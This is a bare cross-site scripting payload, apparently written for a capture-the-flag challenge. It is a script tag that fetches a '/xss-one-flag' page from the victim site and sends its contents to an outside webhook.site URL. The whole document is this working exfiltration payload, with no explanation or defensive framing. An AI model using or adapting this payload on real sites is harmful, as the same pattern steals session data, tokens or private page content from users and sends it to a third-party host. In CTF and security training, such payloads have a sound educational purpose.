<script>
    fetch('/xss-one-flag')
    .then(response => response.text())
    .then(flag => {
        fetch('https://webhook.site/857afba4-b340-4d10-80f7-8fdf586eab86?data=' + (flag));
    });
</script>